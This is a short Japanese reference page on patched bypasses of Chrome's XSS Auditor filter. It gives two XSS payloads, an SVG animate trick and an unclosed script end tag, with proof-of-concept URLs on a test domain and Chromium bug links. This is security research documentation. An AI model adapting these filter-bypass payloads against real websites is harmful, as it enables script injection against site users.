塞がれたバイパスを参考までに掲載。

# XSS Auditor
## SVGアニメーションのvalues属性の利用(Chrome)

補足:

Chrome 59で修正。

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=709365

https://vulnerabledoma.in/bypass/text?q=%3Csvg%3E%3Canimate%20href=%23x%20attributeName=href%20values=%26%23x3000%3Bjavascript:alert(1)%20/%3E%3Ca%20id=x%3E%3Crect%20width=100%20height=100%20/%3E%3C/a%3E
```html
<svg><animate href=#x attributeName=href values=&#x3000;javascript:alert(1) /><a id=x><rect width=100 height=100 /></a>
```
### 半端なscriptタグの閉じタグの利用(Chromeのみ)
補足:

Chrome 61で修正。

攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. 直後に空白文字がある

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=742459

PoC:

https://vulnerabledoma.in/bypass/text?type=4&q=%3Cscript%3Ealert(1)%3C/script
```html
<div> <script>alert(1)</script </div><div id="x"></div>
```
# IE/EdgeのXSSフィルター
WIP